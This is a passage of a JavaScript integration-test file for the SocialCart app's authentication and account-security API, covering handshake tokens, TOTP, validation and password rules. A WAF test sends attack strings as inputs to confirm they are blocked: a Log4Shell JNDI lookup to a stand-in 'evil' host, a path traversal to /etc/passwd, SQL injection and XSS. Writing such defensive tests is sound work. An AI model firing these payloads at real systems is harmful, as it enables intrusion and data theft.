/**
 * ============================================================================
 * STRICT TEST FILE POLICY — FILE 2 OF 3 (REAL HTTP API & SERVER TESTS)
 * ============================================================================
 * This repository enforces EXACTLY 3 test files inside tests/:
 *   1. tests/mock-and-unit.mjs   (Unit, Static Wiring, Spies & Emulated Integrations)
 *   2. tests/real-api.mjs        (Real HTTP API, Restart, Rate-Limit & Prod Server)
 *   3. tests/playwright-e2e.mjs  (Real Chromium Playwright E2E Suites)
 *
 * DO NOT create any new test/spec files anywhere in this repository.
 * Add new real HTTP/API/server integration tests ONLY to this file.
 * ============================================================================
 */

import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import crypto from 'node:crypto';
import { spawn, execFileSync } from 'node:child_process';
import { build as esbuildBuild } from 'esbuild';
import { chromium } from 'playwright';


class __SuiteExit extends Error {
  constructor(code) {
    super('SUITE_EXIT_' + code);
    this.code = Number(code) || 0;
  }
}

async function __runAll(label, suites) {
  console.log('\n####################################################################');
  console.log('RUNNING ' + label + ' (' + suites.length + ' suites)');
  console.log('####################################################################');
  const onlyRaw = (process.env.ONLY || '').trim();
  const only = onlyRaw ? onlyRaw.split(',').map(s => s.trim().toLowerCase()).filter(Boolean) : null;
  const results = [];
  for (const [name, fn] of suites) {
    if (only && !only.some(k => name.toLowerCase().includes(k))) continue;
    const t0 = Date.now();
    console.log('\n>>> START SUITE: ' + name);
    let ok = true;
    let errMsg = '';
    try {
      await fn((code = 0) => { throw new __SuiteExit(code); });
    } catch (err) {
      if (err instanceof __SuiteExit) {
        if (err.code !== 0) {
          ok = false;
          errMsg = 'exit code ' + err.code;
        }
      } else {
        ok = false;
        errMsg = err?.stack || err?.message || String(err);
      }
    }
    const sec = ((Date.now() - t0) / 1000).toFixed(1);
    results.push({ name, ok, sec, errMsg });
    console.log((ok ? '✅ SUITE PASSED: ' : '❌ SUITE FAILED: ') + name + ' (' + sec + 's)' + (errMsg ? ' — ' + errMsg : ''));
  }
  const passed = results.filter(r => r.ok).length;
  const failed = results.filter(r => !r.ok).length;
  console.log('\n====================================================================');
  console.log(label + ' SUMMARY: ' + passed + ' PASSED | ' + failed + ' FAILED (total ' + results.length + ')');
  console.log('====================================================================');
  if (failed > 0 || results.length === 0) process.exit(1);
}


// ============================================================================
// SUITE: suite_auth_security_api
// ============================================================================
async function suite_auth_security_api(__suiteExit) {

  try {
    
    
    
    
    // Comprehensive Auth & Account Security Test Suite matching SocialCart (Sections 1–8)
    // Covers all missing API, security, cryptographic, rate-limit, session, 2FA, Step-Up,
    // WebAuthn, email-change, password-change/reset, delete-account, and client-helper tests.
    // Runs without requiring Playwright Chromium, using isolated server instances and clean data snapshots.
    
    const DEV_PORT = Number(process.env.TEST_DEV_PORT) || 3191;
    const PROD_PORT = Number(process.env.TEST_PROD_PORT) || 3192;
    const RL_PORT = Number(process.env.TEST_RL_PORT) || 3193;
    const NGINX_PORT = Number(process.env.TEST_NGINX_PORT) || 3194;
    const DIST_SERVER = path.join(process.cwd(), 'dist', 'server.cjs');
    const DATA_DIR = path.join(process.cwd(), 'data');
    const DATA_FILES = [
      'users.json',
      'posts.json',
      'products.json',
      'orders.json',
      'conversations.json',
      'carts.json',
      'revoked_users.json',
      'sessions.json',
      'revoked_tokens.json',
      'auth_security_state.json'
    ];
    
    const TEST_SECRET = 'socialcart_test_live_bot_secret_0123456789abcdef';
    const PROD_SESSION_SECRET = crypto.randomBytes(32).toString('hex');
    const runId = Date.now().toString().slice(-6);
    const results = [];
    
    const USE_COLOR = !process.env.NO_COLOR;
    const ANSI = {
      green: (s) => (USE_COLOR ? `\x1b[32m${s}\x1b[0m` : String(s)),
      red: (s) => (USE_COLOR ? `\x1b[31m${s}\x1b[0m` : String(s)),
      boldGreen: (s) => (USE_COLOR ? `\x1b[1;32m${s}\x1b[0m` : String(s)),
      boldRed: (s) => (USE_COLOR ? `\x1b[1;31m${s}\x1b[0m` : String(s))
    };
    
    function record(id, section, ok, name, detail = '') {
      results.push({ id, section, status: ok ? 'PASS' : 'FAIL', name, detail: String(detail) });
      if (ok) {
        console.log(ANSI.green(`✅ [PASS] ${id} ${name}`));
      } else {
        console.error(ANSI.red(`❌ [FAIL] ${id} ${name}: ${detail}`));
      }
    }
    
    function sleep(ms) {
      return new Promise(r => setTimeout(r, ms));
    }
    
    function toArabicDigits(s) {
      return String(s || '').replace(/\d/g, d => '٠١٢٣٤٥٦٧٨٩'[Number(d)]);
    }
    
    function toPersianDigits(s) {
      return String(s || '').replace(/\d/g, d => '۰۱۲۳۴۵۶۷۸۹'[Number(d)]);
    }
    
    function toFullwidthDigits(s) {
      return String(s || '').replace(/\d/g, d => String.fromCharCode(0xFF10 + Number(d)));
    }
    
    // RFC 6238 TOTP generator matching serverAuthSecurity.ts
    const BASE32_ALPHABET = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
    function base32Decode(str) {
      const clean = String(str || '').toUpperCase().replace(/[^A-Z2-7]/g, '');
      let bits = 0;
      let value = 0;
      const out = [];
      for (let i = 0; i < clean.length; i++) {
        const idx = BASE32_ALPHABET.indexOf(clean[i]);
        if (idx < 0) continue;
        value = (value << 5) | idx;
        bits += 5;
        if (bits >= 8) {
          out.push((value >>> (bits - 8)) & 0xff);
          bits -= 8;
        }
      }
      return Buffer.from(out);
    }
    
    function generateTotpForStep(secretBase32, step) {
      const key = base32Decode(secretBase32);
      const msg = Buffer.alloc(8);
      msg.writeBigUInt64BE(BigInt(step));
      const hmac = crypto.createHmac('sha1', key).update(msg).digest();
      const offset = hmac[hmac.length - 1] & 0x0f;
      const bin = ((hmac[offset] & 0x7f) << 24) |
        ((hmac[offset + 1] & 0xff) << 16) |
        ((hmac[offset + 2] & 0xff) << 8) |
        (hmac[offset + 3] & 0xff);
      return String(bin % 1000000).padStart(6, '0');
    }
    
    function generateCurrentTotp(secretBase32, offsetSteps = 0) {
      return generateTotpForStep(secretBase32, Math.floor(Date.now() / 30000) + offsetSteps);
    }
    
    function extractCookie(res, name) {
      const list = typeof res.headers.getSetCookie === 'function'
        ? res.headers.getSetCookie()
        : (res.headers.get('set-cookie') ? [res.headers.get('set-cookie')] : []);
      for (const h of list) {
        const part = h.split(';')[0] || '';
        if (part.startsWith(`${name}=`)) return part;
      }
      return '';
    }
    
    function getAllSetCookies(res) {
      return typeof res.headers.getSetCookie === 'function'
        ? res.headers.getSetCookie()
        : (res.headers.get('set-cookie') ? [res.headers.get('set-cookie')] : []);
    }
    
    function mergeCookieHeaders(...headers) {
      const map = new Map();
      for (const raw of headers) {
        if (!raw) continue;
        for (const part of String(raw).split(';')) {
          const trimmed = part.trim();
          const eq = trimmed.indexOf('=');
          if (eq > 0) map.set(trimmed.slice(0, eq), trimmed.slice(eq + 1));
        }
      }
      return Array.from(map.entries()).map(([k, v]) => `${k}=${v}`).join('; ');
    }
    
    function snapshotDataDir() {
      const snap = {};
      for (const f of DATA_FILES) {
        const p = path.join(DATA_DIR, f);
        snap[f] = fs.existsSync(p) ? fs.readFileSync(p, 'utf8') : null;
      }
      return snap;
    }
    
    function restoreDataDir(snap) {
      for (const f of DATA_FILES) {
        const p = path.join(DATA_DIR, f);
        if (snap[f] === null) {
          if (fs.existsSync(p)) {
            try { fs.unlinkSync(p); } catch {}
          }
        } else {
          fs.writeFileSync(p, snap[f], 'utf8');
        }
      }
    }
    
    function writeCleanDataDir() {
      if (!fs.existsSync(DATA_DIR)) fs.mkdirSync(DATA_DIR, { recursive: true });
      for (const f of ['users.json', 'posts.json', 'products.json', 'orders.json', 'conversations.json', 'revoked_users.json']) {
        fs.writeFileSync(path.join(DATA_DIR, f), '[]', 'utf8');
      }
      for (const f of ['carts.json', 'sessions.json']) {
        fs.writeFileSync(path.join(DATA_DIR, f), '{}', 'utf8');
      }
      for (const f of ['revoked_tokens.json', 'auth_security_state.json']) {
        const p = path.join(DATA_DIR, f);
        if (fs.existsSync(p)) fs.unlinkSync(p);
      }
    }
    
    async function waitForHealth(baseUrl, timeoutMs = 20000) {
      const start = Date.now();
      while (Date.now() - start < timeoutMs) {
        try {
          const r = await fetch(`${baseUrl}/api/health`);
          if (r.ok) return true;
        } catch {}
        await sleep(150);
      }
      throw new Error(`Server did not become healthy at ${baseUrl}`);
    }
    
    function startServerInstance({ port, env = {} }) {
      if (!fs.existsSync(DIST_SERVER)) {
        throw new Error(`Built server not found at ${DIST_SERVER}. Run "npm run build" first.`);
      }
      const child = spawn('node', [DIST_SERVER], {
        env: {
          ...process.env,
          PORT: String(port),
          NODE_ENV: 'development',
          GMAIL_USER: '',
          GMAIL_APP_PASSWORD: '',
          RESEND_API_KEY: '',
          STRIPE_SECRET_KEY: '',
          TURNSTILE_SECRET_KEY: '',
          TURNSTILE_SITE_KEY: '',
          ...env
        },
        stdio: ['ignore', 'pipe', 'pipe']
      });
      let logs = '';
      child.stdout.on('data', d => { logs += d.toString(); });
      child.stderr.on('data', d => { logs += d.toString(); });
      return {
        child,
        base: `http://127.0.0.1:${port}`,
        getLogs: () => logs,
        stop: async () => {
          if (child.exitCode !== null) return;
          child.kill('SIGTERM');
          await new Promise(resolve => {
            const t = setTimeout(() => { try { child.kill('SIGKILL'); } catch {} resolve(); }, 3000);
            child.once('exit', () => { clearTimeout(t); resolve(); });
          });
        }
      };
    }
    
    async function req(base, method, endpoint, body = undefined, headers = {}) {
      const res = await fetch(`${base}${endpoint}`, {
        method,
        headers: {
          ...(body !== undefined ? { 'Content-Type': 'application/json' } : {}),
          'User-Agent': 'Mozilla/5.0 SocialCartTestBrowser/1.0',
          ...headers
        },
        ...(body !== undefined ? { body: JSON.stringify(body) } : {})
      });
      const text = await res.text();
      let json = null;
      try { json = JSON.parse(text); } catch {}
      return { res, status: res.status, text, json };
    }
    
    async function registerApiUser(base, u, headers = {}) {
      const res = await req(base, 'POST', '/api/users', u, headers);
      if (res.status !== 201 && res.status !== 200) {
        return { ...res, cookie: '', keyring: '', user: undefined };
      }
      const createdUser = res.json?.user || res.json;
      let cookie = extractCookie(res.res, 'sc_session');
      let keyring = extractCookie(res.res, 'sc_keyring');
      if (!cookie && u?.password) {
        const loginRes = await req(base, 'POST', '/api/auth/login', {
          identifier: u.email || u.username,
          password: u.password
        }, {
          ...headers,
          'x-live-test-secret': TEST_SECRET
        });
        cookie = extractCookie(loginRes.res, 'sc_session');
        keyring = extractCookie(loginRes.res, 'sc_keyring');
      }
      return { ...res, status: res.status === 200 ? 201 : res.status, cookie, keyring, user: createdUser };
    }
    
    async function registerVerifiedApiUser(base, u, headers = {}) {
      const initRes = await req(base, 'POST', '/api/auth/register-init', u, {
        'x-live-test-secret': TEST_SECRET,
        ...headers
      });
      if (initRes.status !== 200 || !initRes.json?.devPreviewCode) {
        return { ...initRes, cookie: '', keyring: '', user: null };
      }
      const verRes = await req(base, 'POST', '/api/auth/register-verify', {
        email: u.email,
        otpCode: initRes.json.devPreviewCode
      }, headers);
      const cookie = extractCookie(verRes.res, 'sc_session');
      const keyring = extractCookie(verRes.res, 'sc_keyring');
      return { ...verRes, cookie, keyring, user: verRes.json?.user };
    }
    
    async function reqRaw(base, method, endpoint, rawBody, headers = {}) {
      const res = await fetch(`${base}${endpoint}`, {
        method,
        headers: {
          'Content-Type': 'application/json',
          'User-Agent': 'Mozilla/5.0 SocialCartTestBrowser/1.0',
          ...headers
        },
        body: rawBody
      });
      const text = await res.text();
      let json = null;
      try { json = JSON.parse(text); } catch {}
      return { res, status: res.status, text, json };
    }
    
    async function runClientUtilsTests() {
      // Import client utility module using dynamic tsx loader fallback or evaluate equivalent contract tests via node --import tsx?
      // Instead, execute a short tsx one-liner importing ./src/utils/authSecurity.ts directly so real TS code is verified!
      const { execFileSync } = await import('node:child_process');
      const script = `
        import {
          normalizeOtpDigits,
          canonicalizeEmail,
          isDisposableEmail,
          validateEmailFormat,
          validateUsernameFormat,
          computePasswordEntropyBits,
          validatePasswordStrength,
          generateSecureRandomHex,
          hashLocalSecretPBKDF2,
          verifyLocalSecretPBKDF2,
          CooldownStorage,
          isValidRpDomain
        } from './src/utils/authSecurity.ts';
    
        (async () => {
          const out = {};
          // 1.41 / 1.60 normalizeOtpDigits
          out.normArabic = normalizeOtpDigits('\\u200B١٢-٣٤\\u200F٥٦\\uFEFF99');
          out.normPersian = normalizeOtpDigits('۰۹۸۷۶۵');
          out.normFullwidth = normalizeOtpDigits('１２３４５６');
    
          // 1.27 canonicalizeEmail (Gmail only)
          out.canonDot = canonicalizeEmail('a.b.c+tag@googlemail.com');
          out.canonNonGmail = canonicalizeEmail('A.B+tag@Outlook.com');
    
          // 1.23 disposable domains
          out.dispBad = isDisposableEmail('x@mailinator.com') && isDisposableEmail('x@yopmail.com') && isDisposableEmail('x@tempmail.com');
          out.dispGood = !isDisposableEmail('x@gmail.com') && !isDisposableEmail('x@university.edu') && !isDisposableEmail('x@company.org');
    
          // 1.20 email format
          out.emailBad = !validateEmailFormat('a@b.c').valid && !validateEmailFormat('a..b@gmail.com').valid && !validateEmailFormat('a@b..com').valid && !validateEmailFormat('a@.b.com').valid && !validateEmailFormat(('a'.repeat(65))+'@gmail.com').valid && !validateEmailFormat('a@b.1').valid && !validateEmailFormat('a@b').valid;
          out.emailGood = validateEmailFormat('valid.user@gmail.com').valid && validateEmailFormat('user@company.org').valid && validateEmailFormat('a@b.co').valid;
    
          // 1.18 / 1.19 username format & reserved
          out.userBad = !validateUsernameFormat('ab').valid && !validateUsernameFormat('a'.repeat(26)).valid && !validateUsernameFormat('a b').valid && !validateUsernameFormat('.abc').valid && !validateUsernameFormat('abc_').valid && !validateUsernameFormat('a..b').valid && !validateUsernameFormat('a__b').valid && !validateUsernameFormat('admin').valid && !validateUsernameFormat('usr_123').valid && !validateUsernameFormat('sub_123').valid;
          out.userGood = validateUsernameFormat('valid_user.1').valid;
    
          // 1.22 / 5.28 password strength & entropy
          out.pwBad = !validatePasswordStrength('').valid && !validatePasswordStrength('Aa1!').valid && !validatePasswordStrength('A'.repeat(65)+'a1!').valid && !validatePasswordStrength('12345678!').valid && !validatePasswordStrength('Abcdefgh!').valid && !validatePasswordStrength('abcdefgh1').valid && !validatePasswordStrength('Password123').valid && !validatePasswordStrength('My_user123!', { username: 'my_user' }).valid && !validatePasswordStrength('Prefix99!x', { email: 'prefix@gmail.com' }).valid;
          out.pwGood = validatePasswordStrength('Str0ng#Pass2026').valid;
          out.entropyOk = computePasswordEntropyBits('Str0ng#Pass2026') >= 32 && computePasswordEntropyBits('aaaa') < 32;
    
          // 1.69 CSPRNG hex (verify hex format & Math.random() is never called)
          const origRandom = Math.random;
          let mathRandCalls = 0;
          Math.random = () => { mathRandCalls++; return origRandom(); };
          let h1 = '';
          let h2 = '';
          try {
            h1 = generateSecureRandomHex(16);
            h2 = generateSecureRandomHex(16);
          } finally {
            Math.random = origRandom;
          }
          out.csprngOk = mathRandCalls === 0 && /^[0-9a-f]{32}$/.test(h1) && /^[0-9a-f]{32}$/.test(h2) && h1 !== h2;
    
          // 8.1 PBKDF2-SHA256 (100,000 iterations + unique 16-byte random salt)
          const hash = await hashLocalSecretPBKDF2('4829');
          const hash2 = await hashLocalSecretPBKDF2('4829');
          const hParts = hash.split('$');
          const saltLen = hParts.length === 4 ? Buffer.from(hParts[2], 'base64').length : 0;
          out.pbkdf2Ok = hParts.length === 4 && hParts[0] === 'pbkdf2' && hParts[1] === '100000' && saltLen === 16 && hash !== hash2 && (await verifyLocalSecretPBKDF2('4829', hash)) && !(await verifyLocalSecretPBKDF2('0000', hash));
    
          // 2.52 CooldownStorage 7-failure 900s lockout & reset
          CooldownStorage.resetFailedUsernameAttempts('t');
          let lockedAt = 0;
          for (let i = 1; i <= 7; i++) {
            const r = CooldownStorage.recordFailedUsernameAttempt('t');
            if (r.locked && !lockedAt) lockedAt = i;
          }
          const rem = CooldownStorage.getRemainingSeconds('anti_spam_t');
          CooldownStorage.resetFailedUsernameAttempts('t');
          const remAfter = CooldownStorage.getRemainingSeconds('anti_spam_t');
          out.cooldownOk = lockedAt === 7 && rem >= 895 && rem <= 900 && remAfter === 0;
    
          // 8.17 isValidRpDomain
          out.rpOk = isValidRpDomain('socialcart.app') && !isValidRpDomain('127.0.0.1') && !isValidRpDomain('localhost:3000');
    
          console.log(JSON.stringify(out));
        })().catch(e => { console.error(e); process.exit(1); });
      `;
      const raw = execFileSync('npx', ['tsx', '-e', script], { encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] });
      const o = JSON.parse(raw.trim().split('\n').pop());
      record('1.41/1.60', 1, o.normArabic === '123456' && o.normPersian === '098765' && o.normFullwidth === '123456',
        'تطبيع أرقام OTP (عربية هندية، فارسية، عريضة، ومحارف BiDi/صفرية العرض)', JSON.stringify({ normArabic: o.normArabic, normPersian: o.normPersian, normFullwidth: o.normFullwidth }));
      record('1.27-util', 1, o.canonDot === 'abc@gmail.com' && o.canonNonGmail === 'a.b+tag@outlook.com',
        'توحيد Gmail/Googlemail فقط دون المساس بنقاط/وسوم النطاقات الأخرى', JSON.stringify({ canonDot: o.canonDot, canonNonGmail: o.canonNonGmail }));
      record('1.23-util', 1, o.dispBad && o.dispGood,
        'حظر نطاقات البريد المؤقت وقبول النطاقات الشرعية (العميل)', JSON.stringify({ dispBad: o.dispBad, dispGood: o.dispGood }));
      record('1.20-util', 1, o.emailBad && o.emailGood,
        'قواعد صيغة البريد الإلكتروني (طول، نقطتان متتاليتان، TLD>=2) في العميل', JSON.stringify({ emailBad: o.emailBad, emailGood: o.emailGood }));
      record('1.18-1.19-util', 1, o.userBad && o.userGood,
        'قواعد صيغة اسم المستخدم وحظر الأسماء المحجوزة ومعرّفات النظام في العميل', JSON.stringify({ userBad: o.userBad, userGood: o.userGood }));
      record('1.22/5.28-util', 1, o.pwBad && o.pwGood && o.entropyOk,
        'قوة كلمة السر وحساب الإنتروبي (>=32 بت) ومنع تضمين الاسم/البريد', JSON.stringify({ pwBad: o.pwBad, pwGood: o.pwGood, entropyOk: o.entropyOk }));
      record('1.69-util', 1, o.csprngOk,
        'توليد القيم العشوائية عبر CSPRNG (WebCrypto) دون Math.random()', JSON.stringify(o.csprngOk));
      record('8.1-util', 8, o.pbkdf2Ok,
        'تشفير PIN/النمط محلياً عبر PBKDF2-SHA256 (100,000 دورة + ملح 16 بايت)', JSON.stringify(o.pbkdf2Ok));
      record('2.52-util', 2, o.cooldownOk,
        'قفل مكافحة السبام في CooldownStorage بالمحاولة 7 لمدة 900 ثانية وتصفيره (وضع الذاكرة)', JSON.stringify(o.cooldownOk));
      record('8.17-util', 8, o.rpOk,
        'التحقق من نطاق WebAuthn rpId (رفض IP الخام والمنافذ)', JSON.stringify(o.rpOk));
    }
    
    async function runDevSuite(base, getLogs = () => '') {
      // =========================================================================
      // SECTION 1: Handshake, Availability, Validation, Registration & Email OTP
      // =========================================================================
      const noHs = await req(base, 'GET', `/api/auth/check-availability?username=free_${runId}`);
      const noHsAlias1 = await req(base, 'GET', `/api/auth/check-unique?username=free_${runId}`);
      const noHsAlias2 = await req(base, 'GET', `/api/users/check-unique?username=free_${runId}`);
      record('1.1', 1,
        noHs.status === 403 && noHs.json?.isBot === true &&
        noHsAlias1.status === 403 && noHsAlias1.json?.isBot === true &&
        noHsAlias2.status === 403 && noHsAlias2.json?.isBot === true,
        'منع فحص التوفر بدون تصريح Handshake عبر جميع المسارات البديلة',
        `${noHs.status},${noHsAlias1.status},${noHsAlias2.status}`);
    
      const fakeHs1 = await req(base, 'GET', `/api/auth/check-availability?username=free_${runId}`, undefined, { 'x-handshake-token': 'sc_hs_fake' });
      const fakeHs2 = await req(base, 'GET', `/api/auth/check-availability?username=free_${runId}`, undefined, { 'x-registration-session-token': 'sc_hs_fake2' });
      const fakeHs3 = await req(base, 'GET', `/api/auth/check-availability?username=free_${runId}`, undefined, { 'x-auth-handshake': 'sc_hs_fake3' });
      record('1.2', 1,
        fakeHs1.status === 403 && fakeHs1.json?.isBot === true && fakeHs1.json?.invalidToken === true &&
        fakeHs2.status === 403 && fakeHs2.json?.isBot === true && fakeHs2.json?.invalidToken === true &&
        fakeHs3.status === 403 && fakeHs3.json?.isBot === true && fakeHs3.json?.invalidToken === true,
        'رفض تصريح Handshake مزوّر عبر جميع الترويسات', `${fakeHs1.status},${fakeHs2.status},${fakeHs3.status}`);
    
      const hs1 = await req(base, 'POST', '/api/auth/handshake', {});
      const hsTok1 = hs1.json?.handshakeToken || '';
      const availOk = await req(base, 'GET', `/api/auth/check-availability?username=free_${runId}`, undefined, { 'x-handshake-token': hsTok1 });
      record('1.3', 1, hs1.status === 200 && hsTok1.startsWith('sc_hs_') && hs1.json?.expiresInSeconds === 600 && availOk.status === 200 && availOk.json?.serverVerified === true,
        'إصدار تصريح Handshake بصلاحية 10 دقائق وفحص التوفر الموثوق', `tok=${hsTok1.slice(0, 10)}, ttl=${hs1.json?.expiresInSeconds}, avail=${availOk.status}`);
    
      const hsUaMismatch = await req(base, 'GET', `/api/auth/check-availability?username=free_${runId}`, undefined, {
        'x-handshake-token': hsTok1,
        'User-Agent': 'DifferentBrowser/9.9'
      });
      record('1.4', 1, hsUaMismatch.status === 403 && hsUaMismatch.json?.isBot === true && hsUaMismatch.json?.invalidToken === true,
        'ربط تصريح Handshake ببصمة المتصفح (User-Agent)', `HTTP ${hsUaMismatch.status}/${hsUaMismatch.json?.isBot}`);
    
      const hsBadBot = await req(base, 'GET', `/api/auth/check-availability?username=free_${runId}`, undefined, {
        'x-handshake-token': hsTok1,
        'x-bot-token': 'sc_bt_forged_invalid'
      });
      record('1.5', 1, hsBadBot.status === 403 && hsBadBot.json?.invalidBotToken === true,
        'رفض خلط تصريح Handshake مع رمز تحقق بشري مزوّر (invalidBotToken)', `HTTP ${hsBadBot.status}, flag=${hsBadBot.json?.invalidBotToken}`);
    
      const availEmpty = await req(base, 'GET', '/api/auth/check-availability', undefined, { 'x-handshake-token': hsTok1 });
      const availUserOnly = await req(base, 'GET', `/api/auth/check-availability?username=free_u_${runId}`, undefined, { 'x-handshake-token': hsTok1 });
      const availEmailOnly = await req(base, 'GET', `/api/auth/check-availability?email=free_e_${runId}@gmail.com`, undefined, { 'x-handshake-token': hsTok1 });
      record('1.10', 1,
        availEmpty.status === 400 && availEmpty.json?.serverVerified === false &&
        availUserOnly.status === 200 && availUserOnly.json?.serverVerified === true && availUserOnly.json?.available === true && availUserOnly.json?.usernameTaken === false && availUserOnly.json?.emailTaken === false &&
        availEmailOnly.status === 200 && availEmailOnly.json?.serverVerified === true && availEmailOnly.json?.available === true && availEmailOnly.json?.usernameTaken === false && availEmailOnly.json?.emailTaken === false,
        'رفض فحص التوفر الفارغ واستقلالية فحص اسم المستخدم عن البريد',
        `empty=${availEmpty.status}, u=${availUserOnly.status}/${availUserOnly.json?.usernameTaken}/${availUserOnly.json?.emailTaken}, e=${availEmailOnly.status}/${availEmailOnly.json?.usernameTaken}/${availEmailOnly.json?.emailTaken}`);
    
      // 1.15 WAF checks (scanners & URL injection payloads)
      const wafSqlmap = await req(base, 'GET', '/api/health', undefined, { 'User-Agent': 'sqlmap/1.8' });
      const wafNikto = await req(base, 'GET', '/api/health', undefined, { 'User-Agent': 'Nikto/2.1.6' });
      const wafJndi = await req(base, 'GET', '/api/health?q=${jndi:ldap://evil/a}');
      const wafTrav = await req(base, 'GET', '/api/users?p=../../etc/passwd');
      const wafSqli = await req(base, 'GET', "/api/health?id=1'%20UNION%20SELECT%20*%20FROM%20users--");
      const wafXss = await req(base, 'GET', '/api/health?x=<script>alert(1)</script>');
      record('1.15', 1, [wafSqlmap, wafNikto, wafJndi, wafTrav, wafSqli, wafXss].every(r => r.status === 403 && r.json?.wafBlocked === true),
        'حجب الماسحات الضوئية وحقن الروابط (Log4j / Traversal / SQLi / XSS) عبر WAF',
        [wafSqlmap, wafNikto, wafJndi, wafTrav, wafSqli, wafXss].map(r => r.status).join(','));
    
      // 1.50 Legacy register aliases disabled
      const l1 = await req(base, 'POST', '/auth/register', { email: 'a@gmail.com', password: 'StrongPassword#123' });
      const l2 = await req(base, 'POST', '/api/register', { email: 'a@gmail.com', password: 'StrongPassword#123' });
      const l3 = await req(base, 'POST', '/register', { email: 'a@gmail.com', password: 'StrongPassword#123' });
      record('1.50', 1, [l1, l2, l3].every(r => r.status === 403 && r.json?.error === 'LEGACY_REGISTER_DISABLED'),
        'إيقاف مسارات التسجيل القديمة الثلاثة فوراً (403 LEGACY_REGISTER_DISABLED)',
        [l1, l2, l3].map(r => r.status).join(','));
    
      // 1.16–1.23 Field validation on /api/auth/register-init (requires botToken or authorized live test header)
      const rNoBot = await req(base, 'POST', '/api/auth/register-init', { displayName: 'No Bot', username: `dnbot_${runId}`, email: `dnbot_${runId}@gmail.com`, password: 'StrongPassword#123' });
      const rShortDn = await req(base, 'POST', '/api/auth/register-init', { displayName: 'A', username: `dn1_${runId}`, email: `dn1_${runId}@gmail.com`, password: 'StrongPassword#123' }, { 'x-live-test-secret': TEST_SECRET });
      const rLongDn = await req(base, 'POST', '/api/auth/register-init', { displayName: 'A'.repeat(51), username: `dn2_${runId}`, email: `dn2_${runId}@gmail.com`, password: 'StrongPassword#123' }, { 'x-live-test-secret': TEST_SECRET });
      const rMinDn = await registerApiUser(base, { id: 'client_spoof_id', displayName: 'AB', username: `dn3_${runId}`, email: `dn3_${runId}@gmail.com`, password: 'StrongPassword#123' });
      const rMaxDn = await registerApiUser(base, { displayName: 'م'.repeat(50), username: `dn4_${runId}`, email: `dn4_${runId}@gmail.com`, password: 'StrongPassword#123' });
      record('1.16/1.51/1.67', 1,
        rNoBot.status === 403 && rNoBot.json?.isBot === true && rShortDn.status === 400 && rLongDn.status === 400 && rMinDn.status === 201 && rMaxDn.status === 201 &&
        rMinDn.user?.id !== 'client_spoof_id' && /^usr_[0-9a-f-]{36}$/i.test(rMinDn.user?.id || ''),
        'إلزام التحقق البشري وحدود الاسم الظاهر (2-50) وسلطة الخادم على معرّف UUIDv4',
        `noBot=${rNoBot.status}/${rNoBot.json?.isBot}, short=${rShortDn.status}, long=${rLongDn.status}, min=${rMinDn.status}, max=${rMaxDn.status}, id=${rMinDn.user?.id}`);
    
      // 1.17 Duplicate displayName allowed
      const rDupDn = await registerApiUser(base, { displayName: 'AB', username: `dn5_${runId}`, email: `dn5_${runId}@gmail.com`, password: 'StrongPassword#123' });
      record('1.17', 1, rDupDn.status === 201,
        'السماح بتكرار الاسم الظاهر مع اختلاف اسم المستخدم والبريد', `HTTP ${rDupDn.status}`);
    
      // 1.18–1.19 Bad & reserved usernames (verify specific validator branch for each group)
      const badUsers = await Promise.all(['ab', 'a'.repeat(26), 'a b', '.abc', 'abc_', 'a..b', 'a__b', 'admin', 'root', 'system', 'socialcart', 'fairshare', 'usr_99', 'sub_99']
        .map((u, i) => req(base, 'POST', '/api/auth/register-init', { displayName: 'Test User', username: u, email: `bu_${i}_${runId}@gmail.com`, password: 'StrongPassword#123' }, { 'x-live-test-secret': TEST_SECRET })));
      const badUserFmtOk = badUsers.slice(0, 7).every(r => r.status === 400 && !String(r.json?.message || '').includes('محجوز للنظام'));
      const badUserReservedOk = badUsers.slice(7).every(r => r.status === 400 && String(r.json?.message || '').includes('محجوز للنظام'));
      record('1.18/1.19', 1, badUserFmtOk && badUserReservedOk,
        'رفض صيغ اسم المستخدم المخالفة والأسماء المحجوزة ومعرّفات النظام بالسبب الصحيح',
        `fmtOk=${badUserFmtOk}, reservedOk=${badUserReservedOk}, failed=${badUsers.filter(r => r.status !== 400).length}/${badUsers.length}`);
    
      // 1.20 / 1.23 Bad & disposable emails (verify disposable domains hit disposable check, not generic format error)
      const badEmails = await Promise.all(['a@b.c', 'a..b@gmail.com', 'a@b..com', 'a@.b.com', 'x@mailinator.com', 'x@tempmail.com', 'x@yopmail.com']
        .map((e, i) => req(base, 'POST', '/api/auth/register-init', { displayName: 'Test User', username: `be_${i}_${runId}`, email: e, password: 'StrongPassword#123' }, { 'x-live-test-secret': TEST_SECRET })));
      const badEmailFmtOk = badEmails.slice(0, 4).every(r => r.status === 400 && !String(r.json?.message || '').includes('المؤقت'));
      const badEmailDispOk = badEmails.slice(4).every(r => r.status === 400 && String(r.json?.message || '').includes('المؤقت'));
      const goodUni = await registerApiUser(base, { displayName: 'Uni User', username: `uni_${runId}`, email: `uni_${runId}@university.edu`, password: 'StrongPassword#123' });
      record('1.20/1.23', 1, badEmailFmtOk && badEmailDispOk && goodUni.status === 201,
        'رفض الإيميلات غير الصالحة والمؤقتة (بالسبب المخصص) وقبول النطاقات الجامعية/الشرعية',
        `fmtOk=${badEmailFmtOk}, dispOk=${badEmailDispOk}, bad=${badEmails.map(r => r.status).join(',')}, uni=${goodUni.status}`);
    
      // 1.22 Weak passwords (verify each case triggers its specific rejection reason)
      const weakPwExpected = ['يرجى إدخال', '8 أحرف', '64 حرفاً', 'حرف إنجليزي', 'رقم واحد', 'شائعة', 'اسم المستخدم', 'بادئة البريد'];
      const weakPws = await Promise.all(['', 'Aa1!', 'A'.repeat(65) + 'a1!', '12345678!', 'Abcdefgh!', 'Password123', `My_wpuser${runId}#1`, `Wpprefix${runId}!1`]
        .map((pw, i) => req(base, 'POST', '/api/auth/register-init', {
          displayName: 'Test User',
          username: i === 6 ? `wpuser${runId}` : `wp_${i}_${runId}`,
          email: i === 7 ? `wpprefix${runId}@gmail.com` : `wp_${i}_${runId}@gmail.com`,
          password: pw
        }, { 'x-live-test-secret': TEST_SECRET })));
      const weakPwsExact = weakPws.every((r, i) => r.status === 400 && String(r.json?.message || '').includes(weakPwExpected[i]));
      record('1.22', 1, weakPwsExact,
        'رفض كلمات السر الضعيفة/القصيرة/الطويلة/الشائعة/المحتوية على الاسم أو البريد بالسبب المخصص',
